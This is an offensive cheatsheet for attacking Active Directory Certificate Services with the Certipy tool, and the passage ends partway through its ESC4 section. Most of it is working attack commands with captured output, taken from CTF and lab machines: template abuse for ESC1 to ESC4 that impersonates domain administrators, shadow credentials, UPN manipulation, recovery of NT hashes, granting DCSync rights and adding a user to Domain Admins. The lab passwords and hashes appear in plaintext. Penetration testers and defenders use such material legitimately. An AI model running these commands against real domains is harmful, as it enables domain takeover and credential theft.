<p align="center"><img src="assets/certipy-banner.svg" alt="A cat sitting in front of a certificate with a gold paw print seal"></p>

# Certipy Cheatsheet

A cheatsheet for attacking Active Directory Certificate Services with Certipy, covering ESC1 to ESC17.

- **GitHub:** https://github.com/ly4k/Certipy
- **Wiki:** https://github.com/ly4k/Certipy/wiki

## Table of Contents

1. [Checklist](#checklist)
2. [ESC Overview](#esc-overview)
3. [Reading the Output](#reading-the-output)
   - [find](#find)
   - [Errors](#errors)
4. [Setup](#setup)
   - [Installation](#installation)
   - [Basic Usage](#basic-usage)
5. [Enumeration](#enumeration)
   - [Find Vulnerable Templates](#find-vulnerable-templates)
   - [Find Everything](#find-everything)
   - [ACLs Beyond -vulnerable](#acls-beyond--vulnerable)
   - [Kerberos and Proxies](#kerberos-and-proxies)
   - [NetExec](#netexec)
6. [Certificates](#certificates)
   - [Authenticate With a Certificate](#authenticate-with-a-certificate)
   - [LDAP Shell](#ldap-shell)
   - [Pass The Cert](#pass-the-cert)
   - [Convert a PFX](#convert-a-pfx)
7. [Accounts](#accounts)
   - [Shadow Credentials](#shadow-credentials)
   - [Read an Account](#read-an-account)
   - [Change the UPN](#change-the-upn)
8. [Domain Escalation](#domain-escalation)
   - [ESC1](#esc1)
   - [ESC2](#esc2)
   - [ESC3](#esc3)
   - [ESC4](#esc4)
   - [ESC5](#esc5)
   - [ESC6](#esc6)
   - [ESC7](#esc7)
   - [ESC8](#esc8)
   - [ESC9](#esc9)
   - [ESC10](#esc10)
   - [ESC11](#esc11)
   - [ESC12](#esc12)
   - [ESC13](#esc13)
   - [ESC14](#esc14)
   - [ESC15](#esc15)
   - [ESC16](#esc16)
   - [ESC17](#esc17)
9. [Persistence](#persistence)
   - [Golden Certificate](#golden-certificate)
10. [Gotchas](#gotchas)
   - [Strong Certificate Mapping](#strong-certificate-mapping)
   - [Key Size](#key-size)
   - [Kerberos](#kerberos)
   - [DNS](#dns)
11. [Resources](#resources)
12. [Practice](#practice)

## Placeholders

| Placeholder | Meaning |
|---|---|
| `$username / $password` | credentials of the user you control |
| `$hash` | NT hash, used as `-hashes :$hash` |
| `$domain` | domain name |
| `$dc_ip / $dc_host` | IP and hostname of the domain controller |
| `$ca / $ca_host` | CA name and the server it runs on |
| `$template` | certificate template name |
| `$target_user` | the account you want to impersonate |
| `$victim` | a user you can write to, used for the UPN tricks |
| `$administrator_sid` | SID of the account you impersonate |
| `$listener` | your attacker IP |

Every command also works with `-hashes :$hash` instead of `-p $password`, and with `-k -no-pass` for Kerberos.

## Checklist

- [Find Vulnerable Templates](#find-vulnerable-templates) with every user you compromise
- Match each `[!] Vulnerabilities` line to its section with the [ESC Overview](#esc-overview)
- Check the CA for [ESC6](#esc6), [ESC7](#esc7), [ESC8](#esc8), [ESC11](#esc11) and [ESC16](#esc16), they do not depend on a template
- With write access to users, look at [Shadow Credentials](#shadow-credentials) and the UPN tricks of [ESC9](#esc9), [ESC10](#esc10) and [ESC16](#esc16)
- Turn the certificate into a hash with [Authenticate With a Certificate](#authenticate-with-a-certificate), or an [LDAP Shell](#ldap-shell) and [Pass The Cert](#pass-the-cert) when PKINIT fails
- Once you own the CA server, keep access with a [Golden Certificate](#golden-certificate)

## ESC Overview

| ESC | What is wrong | What you need |
|---|---|---|
| [ESC1](#esc1) | Enrollee supplies the subject and client authentication | Enroll rights on the template |
| [ESC2](#esc2) | Any Purpose EKU or no EKU | Enroll rights on the template |
| [ESC3](#esc3) | Certificate Request Agent EKU | Enroll rights on the template |
| [ESC4](#esc4) | Write access on a template | GenericWrite, WriteDacl or WriteOwner on the template |
| [ESC5](#esc5) | Write access on other PKI objects | Control of the CA server or PKI containers |
| [ESC6](#esc6) | EDITF_ATTRIBUTESUBJECTALTNAME2 on the CA | Enroll rights on any client authentication template |
| [ESC7](#esc7) | Dangerous permissions on the CA | ManageCA or ManageCertificates |
| [ESC8](#esc8) | NTLM relay to web enrollment over HTTP | A way to coerce a DC |
| [ESC9](#esc9) | No security extension on the template | GenericWrite on a user who can enroll |
| [ESC10](#esc10) | Weak certificate mapping on the DC | GenericWrite on a user |
| [ESC11](#esc11) | NTLM relay to ICPR without encryption | A way to coerce a DC |
| [ESC12](#esc12) | CA key on a YubiHSM | A shell on the CA server |
| [ESC13](#esc13) | Issuance policy linked to a group | Enroll rights on the template |
| [ESC14](#esc14) | Weak explicit mapping (altSecurityIdentities) | Write access to the target's altSecurityIdentities, or to a victim's mail |
| [ESC15](#esc15) | Application policy injection on schema v1 templates | Enroll rights on the template |
| [ESC16](#esc16) | Security extension disabled on the CA | GenericWrite on a user who can enroll |
| [ESC17](#esc17) | Enrollee supplies the subject and server authentication | Enroll rights on the template |

## Reading the Output

### find

| Field | Meaning |
|---|---|
| `Enrollee Supplies Subject : True` | you choose the identity in the certificate (ESC1, ESC15, ESC17) |
| `Client Authentication : True` | the certificate can be used to log on |
| `Any Purpose : True` | the certificate can be used for anything, including as an enrollment agent (ESC2) |
| `Enrollment Agent : True` | the certificate can request certificates for other users (ESC3) |
| `Requires Manager Approval : True` | requests wait for a CA officer, see [ESC7](#esc7) |
| `Authorized Signatures Required : 1` | the request must be signed by an enrollment agent |
| `Schema Version : 1` | old template, check [ESC15](#esc15) |
| `User Enrollable Principals` | who can enroll, the reason a template is or is not flagged for your user |
| `User Specified SAN : Enabled` | the CA accepts a SAN on any request, see [ESC6](#esc6) |
| `Web Enrollment HTTP Enabled : True` | relay target, see [ESC8](#esc8) |
| `Enforce Encryption for Requests : Disabled` | relay target over RPC, see [ESC11](#esc11) |
| `Disabled Extensions : 1.3.6.1.4.1.311.25.2` | no SID in any certificate, see [ESC16](#esc16) |
| `Minimum RSA Key Length : 4096` | add `-key-size 4096` to `req` |

### Errors

| Message | Meaning |
|---|---|
| `Object SID mismatch between certificate and user` | the certificate has no SID or the wrong one, request it again with `-sid` |
| `CERTSRV_E_TEMPLATE_DENIED` | your user is not allowed to enroll in this template |
| `CERTSRV_E_KEY_LENGTH` | the template needs a bigger key, add `-key-size 4096` |
| `CERTSRV_E_SUBJECT_EMAIL_REQUIRED` | the template puts the email in the certificate and the user has no `mail` attribute, set one |
| `Access denied: Insufficient permissions to issue certificate` | you are not a CA officer yet, see [ESC7](#esc7) |
| `KDC_ERR_PADATA_TYPE_NOSUPP` | the KDC has no valid Domain Controller or Domain Controller Authentication certificate of its own (missing, expired, or the CA cannot be reached), so it rejects PKINIT even with a valid certificate. Use the certificate over LDAP with [LDAP Shell](#ldap-shell) or [Pass The Cert](#pass-the-cert) |
| `KDC_ERROR_CLIENT_NOT_TRUSTED` | the certificate does not chain to a CA in the NTAuth store of that DC, common with forged certificates and across forests. Use [Pass The Cert](#pass-the-cert) |
| `KDC_ERR_CLIENT_REVOKED` | the account is disabled or locked out |
| `KRB_AP_ERR_SKEW` | clock skew with the DC, run `sudo ntpdate $dc_ip` |
| `Could not find identification in the provided certificate` | add `-username` and `-domain` to `auth` |
| `INSUFF_ACCESS_RIGHTS` | no write access to `msDS-KeyCredentialLink`, so no shadow credentials |
| `DNS resolution failed` | see [DNS](#dns) |
| `DC host (-dc-host) not specified and Kerberos authentication is used` | add `-dc-host $dc_host` |
| `LDAP channel binding or signing is required` | use LDAPS with channel binding, the error gives the flags |
| `E_ACCESSDENIED via CSRA` | harmless in `find`, Certipy falls back to the remote registry |

## Setup

### Installation

Using pipx

```
pipx install git+https://github.com/ly4k/Certipy
```

Using uv

```
uv tool install git+https://github.com/ly4k/Certipy
```

Using pip in a virtual environment

```
$ python3 -m venv certipy-venv
$ source certipy-venv/bin/activate
$ pip install certipy-ad
```

Upgrading

```
$ pipx upgrade certipy-ad
$ uv tool upgrade certipy-ad
```

### Basic Usage

Every command takes the same authentication options. Use `-hashes :$hash` instead of `-p`, or `-k` with a ticket in `KRB5CCNAME`.

```
certipy <command> -u $username@$domain -p $password -dc-ip $dc_ip
```

Commands: `find`, `req`, `auth`, `shadow`, `account`, `template`, `ca`, `relay`, `forge`, `cert`

## Enumeration

### Find Vulnerable Templates

Lists the CAs and the templates the current user can abuse, with the ESC each one is vulnerable to. A template is only flagged when the user you run it with can exploit it, so run it again for each compromised user.

```
certipy find -u $username@$domain -p $password -dc-ip $dc_ip -vulnerable -enabled -stdout
```

```
$ certipy find -u cert_admin@tombwatcher.htb -p P@ssw0rd -target tombwatcher.htb -dc-ip 10.129.218.24 -vulnerable -enabled -stdout
Certipy v5.0.2 - by Oliver Lyak (ly4k)
...[snip]...
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : tombwatcher-CA-1
    DNS Name                            : DC01.tombwatcher.htb
    Certificate Subject                 : CN=tombwatcher-CA-1, DC=tombwatcher, DC=htb
...[snip]...
Certificate Templates
  0
    Template Name                       : WebServer
    Display Name                        : Web Server
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : False
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
...[snip]...
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\cert_admin
    [!] Vulnerabilities
      ESC15                             : Enrollee supplies subject and schema version is 1.
    [*] Remarks
      ESC15                             : Only applicable if the environment has not been patched. See CVE-2024-49019 or the wiki for more details.
```

### Find Everything

Saves the full output as text and JSON.

```
certipy find -u $username@$domain -p $password -dc-ip $dc_ip
```

### ACLs Beyond -vulnerable

The thing that Certipy and Certify always miss is that `-vulnerable` only checks the context of the user you run it with, so it flags what that one user can abuse right now and nothing else. Templates and the CA are Tier 0, so any write ACL on them, or an ESC1 template a user cannot enroll in yet, is a tiering break worth catching even when no ESC is reachable today. Run `find` without `-vulnerable` to keep the full JSON, then review the object control ACLs yourself, or parse them with [certipyPermParse.py](https://github.com/Yeeb1/shelf/tree/main/tools#certipypermparsepy---parse-certipy-json-output-for-acl-anomalies), which flags inbound ACLs from principals that are not Domain Admin.

### Kerberos and Proxies

With Kerberos, set the DC hostname. Through a SOCKS proxy, force DNS over TCP.

```
$ certipy find -u $username@$domain -k -no-pass -target $dc_host -dc-host $dc_host -vulnerable -stdout
$ proxychains4 -q certipy find -u $username@$domain -p $password -dc-ip $dc_ip -ns $dc_ip -dns-tcp -vulnerable -stdout
```

### NetExec

Quick check for a CA without running a full find

```
$ netexec ldap $dc_ip -u $username -p $password -M adcs
$ netexec smb $dc_ip -M enum_ca
```

Run certipy find through NetExec

```
netexec ldap $dc_ip -u $username -p $password -M certipy-find
```

```
$ netexec ldap 10.244.0.10 -u 'dator$' -p 'vy6A8VGpN7gMxZ' -M certipy-find
LDAP        10.244.0.10     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:hack.lu) (signing:Enforced) (channel binding:When Supported)
LDAP        10.244.0.10     389    DC01             [+] hack.lu\dator$:vy6A8VGpN7gMxZ
...[snip]...
CERTIPY-... 10.244.0.10     389    DC01             Certificate Templates
CERTIPY-... 10.244.0.10     389    DC01               0
CERTIPY-... 10.244.0.10     389    DC01                 Template Name                       : köttbullar
CERTIPY-... 10.244.0.10     389    DC01                 Display Name                        : köttbullar
CERTIPY-... 10.244.0.10     389    DC01                 Certificate Authorities             : hack-DC01-CA
CERTIPY-... 10.244.0.10     389    DC01                 Enabled                             : True
CERTIPY-... 10.244.0.10     389    DC01                 Client Authentication               : True
CERTIPY-... 10.244.0.10     389    DC01                 Enrollment Agent                    : False
CERTIPY-... 10.244.0.10     389    DC01                 Any Purpose                         : False
CERTIPY-... 10.244.0.10     389    DC01                 Enrollee Supplies Subject           : True
...[snip]...
CERTIPY-... 10.244.0.10     389    DC01                 [+] User Enrollable Principals      : HACK.LU\Domändatorer
CERTIPY-... 10.244.0.10     389    DC01                 [!] Vulnerabilities
CERTIPY-... 10.244.0.10     389    DC01                   ESC1                              : Enrollee supplies subject and template allows client authentication.
CERTIPY-... 10.244.0.10     389    DC01                   ESC15                             : Enrollee supplies subject and schema version is 1.
```

Writeup: [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-1-Hack-lu-CTF-2025/#ADCS)

## Certificates

### Authenticate With a Certificate

Gets a TGT through PKINIT, saves it as a ccache and recovers the NT hash of the account.

```
certipy auth -pfx $username.pfx -dc-ip $dc_ip
```

```
$ certipy auth -pfx ryan.k.pfx -domain certificate.htb -username ryan.k -dc-ip 10.129.99.192
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'ryan.k@certificate.htb'
[*]     Security Extension SID: 'S-1-5-21-515537669-4223687196-3249690583-1117'
[*] Using principal: 'ryan.k@certificate.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ryan.k.ccache'
[*] Wrote credential cache to 'ryan.k.ccache'
[*] Trying to retrieve NT hash for 'ryan.k'
[*] Got hash for 'ryan.k@certificate.htb': aad3b435b51404eeaad3b435b51404ee:b1bc3d70e70f4f36b1509a65ae1a2ae6
```

When the certificate holds no identity, give the user and domain

```
certipy auth -pfx $username.pfx -dc-ip $dc_ip -username $username -domain $domain
```

### LDAP Shell

When Kerberos refuses the certificate (`KDC_ERR_PADATA_TYPE_NOSUPP`), authenticate to LDAP over Schannel instead and get an LDAP shell. [Pass The Cert](#pass-the-cert) does the same with more actions.

```
certipy auth -pfx $username.pfx -dc-ip $dc_ip -ldap-shell
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.244.0.10 -ldap-shell
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@hack.lu'
[*]     SAN URL SID: 'S-1-5-21-215134972-1129381140-2588549801-500'
[*]     Security Extension SID: 'S-1-5-21-215134972-1129381140-2588549801-500'
[*] Connecting to 'ldaps://10.244.0.10:636'
[*] Authenticated to '10.244.0.10' as: 'u:HACK\\Administratör'
Type help for list of commands

# whoami
u:HACK\Administratör
```

Writeup: [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-1-Hack-lu-CTF-2025/#ESC15)

### Pass The Cert

When Kerberos refuses the certificate (`KDC_ERR_PADATA_TYPE_NOSUPP` or `KDC_ERROR_CLIENT_NOT_TRUSTED`), use it over LDAP with Schannel through [PassTheCert](https://github.com/AlmondOffSec/PassTheCert). Split the PFX into a certificate and a key, then open an LDAP shell or grant rights directly.

```
$ certipy cert -pfx $username.pfx -nokey -out $username.crt
$ certipy cert -pfx $username.pfx -nocert -out $username.key
$ python3 passthecert.py -action ldap-shell -crt $username.crt -key $username.key -domain $domain -dc-ip $dc_ip
$ python3 passthecert.py -action modify_user -crt $username.crt -key $username.key -target $target_user -elevate -domain $domain -dc-host $dc_host
```

A forged certificate rejected by the KDC

```
$ certipy auth -pfx administrator_forged.pfx -dc-ip 172.16.13.100 -username administrator
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: administrator@shinra-lab.vl
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERROR_CLIENT_NOT_TRUSTED(Reserved for PKINIT)
```

```
$ certipy cert -pfx administrator_forged.pfx -nokey -out administrator.crt
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Writing certificate and  to 'administrator.crt'
```

```
$ certipy cert -pfx administrator_forged.pfx -nocert -out administrator.key
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Writing private key to 'administrator.key'
```

Grant DCSync rights to an account you control

```
$ python3 PassTheCert/Python/passthecert.py -action modify_user -crt administrator.crt -key administrator.key -target sql02$ -elevate -domain shinra-lab.vl -dc-host dc.shinra-lab.vl
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Granted user 'sql02$' DCSYNC rights!
```

Or open an LDAP shell, here on a DC without PKINIT support

```
$ python3 passthecert.py -action ldap-shell -crt user.crt -key user.key -domain authority.htb -dc-ip 10.10.11.222

# add_user_to_group svc_ldap "Domain Admins"
Adding user: svc_ldap to group Domain Admins result: OK
```

### Convert a PFX

Split a PFX into a certificate and a key for tools like PassTheCert or evil-winrm

```
$ certipy cert -pfx $username.pfx -nokey -out $username.crt
$ certipy cert -pfx $username.pfx -nocert -out $username.key
```

```
$ certipy cert -pfx administrator.pfx -nokey -out user.crt
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Writing certificate and  to 'user.crt'
```

Remove the password of a PFX

```
certipy cert -export -pfx $username.pfx -password $pfx_password -out unprotected.pfx
```

```
$ certipy cert -export -pfx baker.pfx -password newpassword -out unprotected_baker.pfx
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Writing PFX to 'unprotected_baker.pfx'
```

## Accounts

### Shadow Credentials

With write access to `msDS-KeyCredentialLink` (GenericWrite or GenericAll on the account), add a key credential, authenticate with it and get the NT hash. `auto` removes the key credential afterwards.

```
certipy shadow auto -u $username@$domain -p $password -dc-ip $dc_ip -account $target_user
```

```
$ certipy shadow auto -u judith.mader@certified.htb -p 'judith09' -account 'management_svc' -dc-ip 10.129.227.208
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Targeting user 'management_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'dcf709d4-16d6-2b97-c798-a13b98bd9217'
[*] Adding Key Credential with device ID 'dcf709d4-16d6-2b97-c798-a13b98bd9217' to the Key Credentials for 'management_svc'
[*] Successfully added Key Credential with device ID 'dcf709d4-16d6-2b97-c798-a13b98bd9217' to the Key Credentials for 'management_svc'
[*] Authenticating as 'management_svc' with the certificate
[*] Using principal: management_svc@certified.htb
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'management_svc.ccache'
[*] Trying to retrieve NT hash for 'management_svc'
[*] Restoring the old Key Credentials for 'management_svc'
[*] Successfully restored the old Key Credentials for 'management_svc'
[*] NT hash for 'management_svc': a091c1832bcdd4677c28b5a6a1295584
```

### Read an Account

```
certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $target_user read
```

### Change the UPN

The core of ESC9, ESC10 and ESC16. With write access to a user, set its UPN to the account you want to impersonate, request a certificate as that user, then set the UPN back.

```
certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $target_user -upn administrator update
```

```
$ certipy account -u 'p.agila@fluffy.htb' -p prometheusx-303 -dc-ip 10.129.73.41 -upn 'administrator' -user 'ca_svc' update
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator
[*] Successfully updated 'ca_svc'
```

## Domain Escalation

### ESC1

The template lets the enrollee supply the subject, allows client authentication and low privileged users can enroll. Request a certificate for any user.

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template -upn administrator@$domain -sid $administrator_sid
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip
```

Without `-sid`, the certificate has no SID and a patched DC refuses it

```
$ certipy req -u Nigel.Mills -p Sail2Boat3 -dc-ip 10.10.81.2 -target shibuya.vl -ca shibuya-AWSJPDC0522-CA -template ShibuyaWeb -upn _admin -key-size 4096
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 27
[*] Got certificate with UPN '_admin'
[*] Certificate has no object SID
[*] Saved certificate and private key to '_admin.pfx'
```

```
$ certipy auth -pfx _admin.pfx -domain shibuya.vl -username _admin -dc-ip 10.10.81.2
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: _admin@shibuya.vl
[*] Trying to get TGT...
[-] Object SID mismatch between certificate and user '_admin'
```

With `-sid` it works

```
$ certipy req -u Nigel.Mills -p Sail2Boat3 -dc-ip 10.10.81.2 -target shibuya.vl -ca shibuya-AWSJPDC0522-CA -template ShibuyaWeb -upn _admin -sid S-1-5-21-87560095-894484815-3652015022-500 -key-size 4096
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 26
[*] Got certificate with UPN '_admin'
[*] Certificate object SID is 'S-1-5-21-87560095-894484815-3652015022-500'
[*] Saved certificate and private key to '_admin.pfx'
```

```
$ certipy auth -pfx _admin.pfx -domain shibuya.vl -username _admin -dc-ip 10.10.81.2
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: _admin@shibuya.vl
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to '_admin.ccache'
[*] Trying to retrieve NT hash for '_admin'
[*] Got hash for '_admin@shibuya.vl': aad3b435b51404eeaad3b435b51404ee:bab5b2a004eabb11d865f31912b6b430
```

Writeup: [Shibuya](https://seriotonctf.github.io/Shibuya-Vulnlab/#ESC1)

### ESC2

The template has the Any Purpose EKU or no EKU at all. The certificate can act as an enrollment agent, so the abuse is the same as [ESC3](#esc3): request it, then use it to enroll on behalf of another user.

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template User -on-behalf-of '$domain\administrator' -pfx $username.pfx
```

The ShibuyaWeb template was flagged for ESC1, ESC2 and ESC3. Here its certificate is used as an enrollment agent

```
$ certipy req -u Nigel.Mills -p Sail2Boat3 -target-ip 10.10.106.81 -ca shibuya-AWSJPDC0522-CA -template ShibuyaWeb -key-size 4096
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 11
[*] Got certificate without identification
[*] Certificate has no object SID
[*] Saved certificate and private key to 'nigel.mills.pfx'
```

```
$ certipy req -u Nigel.Mills -p Sail2Boat3 -ca shibuya-AWSJPDC0522-CA -target-ip 10.10.106.81 -template User -on-behalf-of _admin -pfx nigel.mills.pfx -key-size 4096
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 13
[*] Got certificate with UPN '_admin@shibuya.vl'
[*] Certificate object SID is 'S-1-5-21-87560095-894484815-3652015022-500'
[*] Saved certificate and private key to '_admin.pfx'
```

```
$ certipy auth -pfx _admin.pfx -domain shibuya.vl -username _admin -dc-ip 10.10.106.81
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: _admin@shibuya.vl
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to '_admin.ccache'
[*] Trying to retrieve NT hash for '_admin'
[*] Got hash for '_admin@shibuya.vl': aad3b435b51404eeaad3b435b51404ee:bab5b2a004eabb11d865f31912b6b430
```

Writeup: [Shibuya](https://seriotonctf.github.io/Shibuya-Vulnlab/#Exploiting-ESC3)

### ESC3

The template has the Certificate Request Agent EKU. Get an enrollment agent certificate, then use it to request a certificate for another user from a template that allows enrollment on behalf of others.

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $agent_template
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template User -on-behalf-of '$domain\administrator' -pfx $username.pfx
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip
```

```
$ certipy req -u lion.sk@certificate.htb -p '!QAZ2wsx' -target-ip 10.129.99.192 -ca Certificate-LTD-CA -template Delegated-CRA
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: CERTIFICATE.HTB.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'Lion.SK@certificate.htb'
[*] Certificate object SID is 'S-1-5-21-515537669-4223687196-3249690583-1115'
[*] Saving certificate and private key to 'lion.sk.pfx'
[*] Wrote certificate and private key to 'lion.sk.pfx'
```

```
$ certipy req -u lion.sk@certificate.htb -p '!QAZ2wsx' -ca Certificate-LTD-CA -target-ip 10.129.99.192 -template SignedUser -on-behalf-of ryan.k -pfx lion.sk.pfx
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: CERTIFICATE.HTB.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 24
[*] Successfully requested certificate
[*] Got certificate with UPN 'ryan.k@certificate.htb'
[*] Certificate object SID is 'S-1-5-21-515537669-4223687196-3249690583-1117'
[*] Saving certificate and private key to 'ryan.k.pfx'
[*] Wrote certificate and private key to 'ryan.k.pfx'
```

```
$ certipy auth -pfx ryan.k.pfx -domain certificate.htb -username ryan.k -dc-ip 10.129.99.192
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'ryan.k@certificate.htb'
[*]     Security Extension SID: 'S-1-5-21-515537669-4223687196-3249690583-1117'
[*] Using principal: 'ryan.k@certificate.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ryan.k.ccache'
[*] Wrote credential cache to 'ryan.k.ccache'
[*] Trying to retrieve NT hash for 'ryan.k'
[*] Got hash for 'ryan.k@certificate.htb': aad3b435b51404eeaad3b435b51404ee:b1bc3d70e70f4f36b1509a65ae1a2ae6
```

### ESC4

You have write access to a template. Overwrite it with a vulnerable configuration (ESC1), request a certificate as any user, then restore it.

```
$ certipy template -u $username@$domain -p $password -dc-ip $dc_ip -template $template -write-default-configuration
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template -upn administrator@$domain -sid $administrator_sid
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip
```

```
$ certipy template -u 'r.martinelli@pong.htb' -k -no-pass -dc-ip '192.168.2.1' -ns '192.168.2.1' -target dc1.ping.htb -template 'SmartcardAuthentication' -write-default-configuration
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'SmartcardAuthentication.json'
[*] Wrote current configuration for 'SmartcardAuthentication' to 'SmartcardAuthentication.json'
[*] Updating certificate template 'SmartcardAuthentication'
[*] Replacing:
[*]     nTSecurityDescriptor: b'\x01\x00\x04\x9c0\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x02\x00\x1c\x00\x01\x00\x00\x00\x00\x00\x14\x00\xff\x01\x0f\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00'
[*]     flags: 66104
[*]     pKIDefaultKeySpec: 2
[*]     pKIKeyUsage: b'\x86\x00'
[*]     pKIMaxIssuingDepth: -1
[*]     pKICriticalExtensions: ['2.5.29.19', '2.5.29.15']
[*]     pKIExpirationPeriod: b'\x00@9\x87.\xe1\xfe\xff'
[*]     pKIExtendedKeyUsage: ['1.3.6.1.5.5.7.3.2']
[*]     pKIDefaultCSPs: ['2,Microsoft Base Cryptographic Provider v1.0', '1,Microsoft Enhanced Cryptographic Provider v1.0']
[*]     msPKI-Enrollment-Flag: 0
[*]     msPKI-Private-Key-Flag: 16
[*]     msPKI-Certificate-Application-Policy: ['1.3.6.1.5.5.7.3.2']
Are you sure you want to apply these changes to 'SmartcardAuthentication'? (y/N): y
[*] Successfully updated 'SmartcardAuthentication'
```

```
$ certipy req -u 'c.roberts@ping.htb' -k -no-pass -ca 'ping-DC1-CA' -template 'SmartcardAuthentication' -upn 'administrator@ping.htb' -dc-ip 10.129.44.172 -dc-host dc1.ping.htb -sid 'S-1-5-21-750635624-2058721901-1932338391-500'
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[!] Target name (-target) not specified and Kerberos authentication is used. This might fail
[*] Requesting certificate via RPC
[*] Request ID is 23
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.129.44.172 -username administrator -domain ping.htb
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@ping.htb'
[*]     SAN URL SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Using principal: 'administrator@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@ping.htb': aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff
```

Restore the template from the saved configuration

```
certipy template -u $username@$domain -p $password -dc-ip $dc_ip -template $template -write-configuration $template.json -no-save
```

Certipy 4.x uses `-save-old` instead of `-write-default-configuration`

```
$ certipy template -username clifford.davey@sendai.vl -password RFmoB2WplgE_3p -template SendaiComputer -save-old -dc-ip 10.10.102.70
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Saved old configuration for 'SendaiComputer' to 'SendaiComputer.json'
[*] Updating certificate template 'SendaiComputer'
[*] Successfully updated 'SendaiComputer'
```

```
$ certipy req -username clifford.davey@sendai.vl -password RFmoB2WplgE_3p -ca sendai-DC-CA -target dc.sendai.vl -template SendaiComputer -upn administrator@sendai.vl
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 4
[*] Got certificate with UPN 'administrator@sendai.vl'
[*] Certificate has no object SID
[*] Saved certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx -domain sendai.vl -username administrator -dc-ip 10.10.102.70
